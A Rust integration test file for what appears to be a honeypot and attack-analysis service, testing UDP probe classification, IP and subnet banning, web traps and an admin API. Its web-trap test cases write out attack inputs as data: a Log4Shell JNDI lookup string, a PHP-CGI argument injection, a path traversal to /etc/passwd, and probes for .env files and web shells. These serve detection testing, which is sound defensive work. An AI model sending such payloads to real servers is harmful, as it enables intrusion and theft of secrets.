use axum::body::Body;
use axum::http::{Method, Request, StatusCode};
use chrono::{Duration as ChronoDuration, Utc};
use http_body_util::BodyExt;
use serde_json::{json, Value};
use std::net::{IpAddr, Ipv4Addr, SocketAddr};
use std::sync::Arc;
use std::time::{Duration, Instant};
use tempfile::TempDir;
use tokio::net::TcpListener;
use tower::ServiceExt;

use obwg_attack_analyzer::analyzer::{
    classify_udp_probe, start_udp_sensor, Engine, EngineOptions, Event,
};
use obwg_attack_analyzer::server::{build_router, ServerOptions};
use obwg_attack_analyzer::store::StateStore;

fn make_test_app(state_path: &str, token: &str) -> (axum::Router, Arc<Engine>) {
    let store = Arc::new(StateStore::open(state_path).expect("open store"));
    let engine = Engine::new(EngineOptions {
        whitelist_cidrs: vec!["203.0.113.0/24".into()],
        ..Default::default()
    });
    let mut cfg = engine.config();
    cfg.tarpit_delay_ms = 0; // fast tests
    engine.update_config(cfg);

    let (router, _st) = build_router(ServerOptions {
        engine: Arc::clone(&engine),
        store,
        admin_token: token.to_string(),
        telegram_bot_token: String::new(),
        telegram_chat_id: String::new(),
        telegram_api_base: String::new(),
        http_addr: "127.0.0.1:9095".into(),
        udp_addr: String::new(),
        firewall_enabled: false,
        mode: obwg_attack_analyzer::cluster::RunMode::Standalone,
        agent_token: String::new(),
        data_dir: std::path::PathBuf::new(),
        feeds_dir: std::path::PathBuf::new(),
        bundle_sign_key: String::new(),
        bundle_pubkey: String::new(),
        canary_agents: Vec::new(),
    });
    (router, engine)
}

async fn body_json(resp: axum::response::Response) -> Value {
    let bytes = resp.into_body().collect().await.unwrap().to_bytes();
    serde_json::from_slice(&bytes).unwrap_or(Value::Null)
}

#[tokio::test]
async fn test_udp_classification_mimicry_and_sensor() {
    let mut dpi = vec![0u8; 148];
    dpi[0..4].copy_from_slice(&1u32.to_le_bytes());
    assert_eq!(classify_udp_probe(&dpi, "").0, "dpi_active_probe");

    let mut ovpn = vec![0u8; 24];
    ovpn[0] = 0x38;
    assert_eq!(classify_udp_probe(&ovpn, "").0, "openvpn_active_probe");

    let mut quic_scan = vec![0u8; 64];
    quic_scan[0] = 0xc3;
    quic_scan[1..5].copy_from_slice(&0xdead_beefu32.to_be_bytes());
    quic_scan[5] = 8;
    quic_scan[6..14].copy_from_slice(&[1, 2, 3, 4, 5, 6, 7, 8]);
    quic_scan[14] = 8;
    quic_scan[15..23].copy_from_slice(&[9, 10, 11, 12, 13, 14, 15, 16]);
    assert_eq!(classify_udp_probe(&quic_scan, "").0, "quic_scanner_probe");

    let mut quic_v1 = quic_scan.clone();
    quic_v1[1..5].copy_from_slice(&0x0000_0001u32.to_be_bytes());
    assert_eq!(classify_udp_probe(&quic_v1, "").0, "quic_active_probe");

    assert_eq!(
        classify_udp_probe(b"OPTIONS sip:100@1.2.3.4 SIP/2.0\r\n", "").0,
        "sip_scanner"
    );
    assert_eq!(
        classify_udp_probe(b"GET / HTTP/1.1\r\nHost: x\r\n", "").0,
        "http_udp_scanner"
    );
    assert_eq!(
        classify_udp_probe(&[0x12, 0x34, 0x01, 0x00, 0x00, 0x01, 0, 0, 0, 0, 0, 0], "").0,
        "dns_scanner"
    );
    assert_eq!(classify_udp_probe(&[1, 2, 3], "bad_mac1").0, "bad_mac1_handshake");
    assert_eq!(
        classify_udp_probe(&[1, 2, 3], "unauthorized_peer").0,
        "unauthorized_peer_key"
    );

    // Anti-amplification verification across all mimicry modes
    let eng = Engine::new(EngineOptions::default());
    for (i, mode) in ["quic_h3", "dns_refused", "sip_404", "silent"].iter().enumerate() {
        let mut cfg = eng.config();
        cfg.udp_mimic_mode = (*mode).to_string();
        eng.update_config(cfg);

        let addr = SocketAddr::new(IpAddr::V4(Ipv4Addr::new(198, 51, 100, 10 + i as u8)), 40000);
        let reply = eng.inspect_and_deceive_udp(&quic_scan, Some(addr), "", "udp/test");
        if *mode == "silent" {
            assert!(reply.is_none(), "silent mode must not reply");
        } else {
            let r = reply.expect("expected mimicry reply");
            assert!(
                !r.is_empty() && r.len() <= quic_scan.len(),
                "mode {mode} violated anti-amplification: {} > {}",
                r.len(),
                quic_scan.len()
            );
        }
    }

    // Standalone async UDP sensor bind + shutdown
    let sensor = start_udp_sensor("127.0.0.1:0", Arc::clone(&eng))
        .await
        .expect("start_udp_sensor");
    assert_ne!(sensor.local_addr().port(), 0);
    sensor.shutdown();
}

#[tokio::test]
async fn test_cidr_sets_whitelist_batch_and_smokescreen_protection() {
    let eng = Engine::new(EngineOptions {
        whitelist_cidrs: vec!["203.0.113.0/24".into()],
        ..Default::default()
    });

    // Safe IPs and overlapping CIDRs must never be blocked
    for safe in [
        "127.0.0.1",
        "10.0.0.5",
        "192.168.10.20",
        "203.0.113.77",
        "203.0.113.0/24",
    ] {
        assert!(eng.is_whitelisted_str(safe), "{safe} must be whitelisted");
        assert!(
            !eng.block_target(safe, "should reject", 5),
            "whitelisted target {safe} must not be banned"
        );
    }

    // Ban an entire CIDR subnet and verify any IP inside it is blocked in O(1)/set lookup
    assert!(eng.block_target_with_duration("198.51.100.0/24", "botnet subnet", 1, 3600));
    assert!(eng.is_blocked_str("198.51.100.42"));
    assert!(!eng.is_blocked_str("198.51.101.42"));

    // Batch block mixed list
    let batch = eng.block_batch(
        &[
            "198.51.101.10".into(),
            "198.51.102.0/24".into(),
            "203.0.113.99".into(),
            "not-an-ip".into(),
        ],
        "batch test",
        3600,
    );
    assert_eq!(batch.blocked.len(), 2);
    assert_eq!(batch.skipped_whitelisted, vec!["203.0.113.99"]);
    assert_eq!(batch.invalid, vec!["not-an-ip"]);
    assert!(eng.is_blocked_str("198.51.101.10"));
    assert!(eng.is_blocked_str("198.51.102.77"));

    // Dynamic trusted IP immediately unblocks matching banned IP
    eng.set_trusted_ips(&["198.51.101.10".into()]);
    assert!(!eng.is_blocked_str("198.51.101.10"));

    // Expiry reap removes expired bans
    assert!(eng.block_target_with_duration("198.51.103.5", "temp", 1, 60));
    assert!(eng.is_blocked_str("198.51.103.5"));
    eng.reap_expired(Utc::now() + ChronoDuration::seconds(120), Instant::now());
    assert!(!eng.is_blocked_str("198.51.103.5"));

    // Anti-Smokescreen DDoS: 1 critical exploit followed by 300 low-severity flood events
    eng.record_event(
        Event {
            id: String::new(),
            timestamp: Utc::now(),
            layer: "http".into(),
            category: "cve_react2shell_rsc_trap".into(),
            severity: "critical".into(),
            source_ip: "198.51.104.1".into(),
            source_port: 0,
            target: "/".into(),
            action: "deceptive_decoy_tarpit".into(),
            details: "Smokescreen hidden exploit".into(),
            payload_hex: String::new(),
            user_agent: String::new(),
        },
        true,
    );
    for i in 0..300 {
        eng.record_event(
            Event {
                id: String::new(),
                timestamp: Utc::now(),
                layer: "udp".into(),
                category: "udp_port_scan".into(),
                severity: "low".into(),
                source_ip: format!("198.51.105.{}", (i % 250) + 1),
                source_port: 10000 + i as u16,
                target: "udp/51821".into(),
                action: "silent_drop".into(),
                details: "flood noise".into(),
                payload_hex: String::new(),
                user_agent: String::new(),
            },
            false,
        );
    }

    let snap = eng.snapshot();
    assert_eq!(snap.events.len(), 250);
    // The 300 flood events evicted the exploit from the general feed,
    // BUT the protected critical_incidents lane MUST still contain it!
    assert_eq!(snap.critical_incidents.len(), 1);
    assert_eq!(snap.critical_incidents[0].category, "cve_react2shell_rsc_trap");
}

#[tokio::test]
async fn test_static_and_dynamic_cve_traps_and_autoban() {
    let (app, eng) = make_test_app("", "test-secret");

    struct Case<'a> {
        method: Method,
        uri: &'a str,
        ip: &'a str,
        headers: &'a [(&'a str, &'a str)],
        want_status: StatusCode,
        want_cat: Option<&'a str>,
        want_banned: bool,
    }

    let cases = [
        Case {
            method: Method::GET,
            uri: "/.env",
            ip: "198.51.100.10",
            headers: &[],
            want_status: StatusCode::OK,
            want_cat: Some("env_secret_leak_trap"),
            want_banned: true,
        },
        Case {
            method: Method::POST,
            uri: "/",
            ip: "198.51.100.11",
            headers: &[("Next-Action", "40a1b2c3")],
            want_status: StatusCode::OK,
            want_cat: Some("cve_react2shell_rsc_trap"),
            want_banned: true,
        },
        Case {
            method: Method::GET,
            uri: "/",
            ip: "198.51.100.12",
            headers: &[("User-Agent", "${jndi:ldap://198.51.100.12:1389/a}")],
            want_status: StatusCode::OK,
            want_cat: Some("cve_log4shell_jndi_trap"),
            want_banned: true,
        },
        Case {
            method: Method::GET,
            uri: "/index.php?-d+allow_url_include=1",
            ip: "198.51.100.13",
            headers: &[],
            want_status: StatusCode::OK,
            want_cat: Some("cve_php_cgi_rce_trap"),
            want_banned: true,
        },
        Case {
            method: Method::GET,
            uri: "/assets/..%2f..%2fetc/passwd",
            ip: "198.51.100.14",
            headers: &[],
            want_status: StatusCode::FORBIDDEN,
            want_cat: Some("cve_path_traversal_trap"),
            want_banned: true,
        },
        Case {
            method: Method::GET,
            uri: "/shell.php",
            ip: "198.51.100.15",
            headers: &[],
            want_status: StatusCode::OK,
            want_cat: Some("cve_php2shell_probe_trap"),
            want_banned: true,
        },
        Case {
            method: Method::GET,
            uri: "/org/repo/src/main/index.php",
            ip: "198.51.100.16",
            headers: &[],
            want_status: StatusCode::NOT_FOUND,
            want_cat: None,
            want_banned: false,
        },
        Case {
            method: Method::GET,
            uri: "/.env",
            ip: "203.0.113.99",
            headers: &[],
            want_status: StatusCode::NOT_FOUND,
            want_cat: None,
            want_banned: false,
        },
    ];

    for tc in cases {
        let mut builder = Request::builder()
            .method(tc.method)
            .uri(tc.uri)
            .header("X-Real-IP", tc.ip);
        for (k, v) in tc.headers {
            builder = builder.header(*k, *v);
        }
        let resp = app
            .clone()
            .oneshot(builder.body(Body::empty()).unwrap())
            .await
            .unwrap();
        assert_eq!(resp.status(), tc.want_status, "uri={}", tc.uri);
        assert_eq!(
            eng.is_blocked_str(tc.ip),
            tc.want_banned,
            "ban mismatch for {}",
            tc.ip
        );
        if let Some(cat) = tc.want_cat {
            let snap = eng.snapshot();
            assert_eq!(snap.events[0].category, cat);
        }
    }

    // Subsequent request from banned IP immediately returns 403 Forbidden
    let resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method(Method::GET)
                .uri("/")
                .header("X-Real-IP", "198.51.100.10")
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::FORBIDDEN);
}

#[tokio::test]
async fn test_management_api_auth_batch_simulate_and_persistence() {
    let dir = TempDir::new().unwrap();
    let state_path = dir.path().join("state.json").to_string_lossy().to_string();
    let token = "super-secret-token";
    let (app, eng) = make_test_app(&state_path, token);

    // 1. Public health
    let resp = app
        .clone()
        .oneshot(Request::get("/api/v1/health").body(Body::empty()).unwrap())
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::OK);

    // 2. Unauthorized rejected
    let resp = app
        .clone()
        .oneshot(Request::get("/api/v1/honeypot").body(Body::empty()).unwrap())
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::UNAUTHORIZED);

    let auth_req = |method: Method, uri: &str, body: Value| {
        Request::builder()
            .method(method)
            .uri(uri)
            .header("Authorization", format!("Bearer {token}"))
            .header("Content-Type", "application/json")
            .body(Body::from(body.to_string()))
            .unwrap()
    };

    // 3. Honeytoken check
    let resp = app
        .clone()
        .oneshot(auth_req(
            Method::POST,
            "/api/v1/auth/check",
            json!({"login": "root", "source_ip": "198.51.100.20", "endpoint": "/login"}),
        ))
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::OK);
    let v = body_json(resp).await;
    assert_eq!(v["honeytoken"], true);
    assert!(eng.is_blocked_str("198.51.100.20"));

    // 4. External ingest
    let resp = app
        .clone()
        .oneshot(auth_req(
            Method::POST,
            "/api/v1/ingest/event",
            json!({
                "layer": "external",
                "category": "ssh_bruteforce",
                "severity": "high",
                "source_ip": "198.51.100.21",
                "target": "tcp/22",
                "details": "5 failed ssh attempts",
                "instant_ban": true
            }),
        ))
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::OK);
    assert!(eng.is_blocked_str("198.51.100.21"));

    // 5. Batch block endpoint
    let resp = app
        .clone()
        .oneshot(auth_req(
            Method::POST,
            "/api/v1/honeypot/block-batch",
            json!({
                "targets": ["198.51.106.0/24", "198.51.107.7", "203.0.113.5"],
                "reason": "bulk threat list",
                "duration_seconds": 0
            }),
        ))
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::OK);
    assert!(eng.is_blocked_str("198.51.106.99"));
    assert!(eng.is_blocked_str("198.51.107.7"));
    assert!(!eng.is_blocked_str("203.0.113.5"));

    // 6. All 8 simulator scenarios
    for (i, sc) in [
        "dpi_probe",
        "quic_probe",
        "web_env_trap",
        "web_3xui_trap",
        "react2shell_rsc",
        "log4shell_jndi",
        "php2shell_probe",
        "honeytoken_login",
    ]
    .iter()
    .enumerate()
    {
        let resp = app
            .clone()
            .oneshot(auth_req(
                Method::POST,
                "/api/v1/honeypot/simulate",
                json!({"scenario": sc, "source_ip": format!("198.51.100.{}", 30 + i)}),
            ))
            .await
            .unwrap();
        assert_eq!(resp.status(), StatusCode::OK, "simulate {sc} failed");
    }

    // 7. Config update + persistence check across fresh instance
    let resp = app
        .clone()
        .oneshot(auth_req(
            Method::PUT,
            "/api/v1/honeypot/config",
            json!({
                "enabled": true,
                "udp_mimic_mode": "dns_refused",
                "web_traps_enabled": true,
                "tarpit_delay_ms": 500,
                "auto_block": true,
                "block_threshold": 4,
                "block_duration_seconds": 7200,
                "telegram_alerts": true,
                "honeytoken_logins": ["root", "canary_ops"],
                "admin_chat_id": "-100999888",
                "trusted_ips": ["198.51.100.250"],
                "update_trusted_ips": true
            }),
        ))
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::OK);

    let (_app2, eng2) = make_test_app(&state_path, token);
    let cfg2 = eng2.config();
    assert_eq!(cfg2.udp_mimic_mode, "dns_refused");
    assert_eq!(cfg2.block_threshold, 4);
    assert_eq!(cfg2.block_duration_seconds, 7200);
    assert!(eng2.is_blocked_str("198.51.106.55"));
    assert!(eng2.is_whitelisted_str("198.51.100.250"));
}

#[tokio::test]
async fn test_sse_stream_realtime() {
    let token = "sse-token";
    let (app, eng) = make_test_app("", token);
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();

    tokio::spawn(async move {
        let _ = axum::serve(
            listener,
            app.into_make_service_with_connect_info::<SocketAddr>(),
        )
        .await;
    });

    let client = reqwest::Client::builder().no_proxy().build().unwrap();
    let mut resp = client
        .get(format!("http://{addr}/api/v1/stream?token={token}"))
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::OK);

    // Wait for initial snapshot
    let mut buf = String::new();
    let deadline = tokio::time::Instant::now() + Duration::from_secs(3);
    while !buf.contains("event: snapshot") {
        let chunk = tokio::time::timeout_at(deadline, resp.chunk())
            .await
            .expect("timeout waiting for snapshot")
            .unwrap()
            .expect("stream closed");
        buf.push_str(&String::from_utf8_lossy(&chunk));
    }

    // Trigger an event -> must receive event: update
    eng.record_event(
        Event {
            id: String::new(),
            timestamp: Utc::now(),
            layer: "http".into(),
            category: "env_secret_leak_trap".into(),
            severity: "critical".into(),
            source_ip: "198.51.100.200".into(),
            source_port: 0,
            target: "/.env".into(),
            action: "deceptive_decoy_tarpit".into(),
            details: "SSE live trigger".into(),
            payload_hex: String::new(),
            user_agent: String::new(),
        },
        true,
    );

    let deadline = tokio::time::Instant::now() + Duration::from_secs(3);
    while !buf.contains("event: update") {
        let chunk = tokio::time::timeout_at(deadline, resp.chunk())
            .await
            .expect("timeout waiting for update")
            .unwrap()
            .expect("stream closed");
        buf.push_str(&String::from_utf8_lossy(&chunk));
    }
}
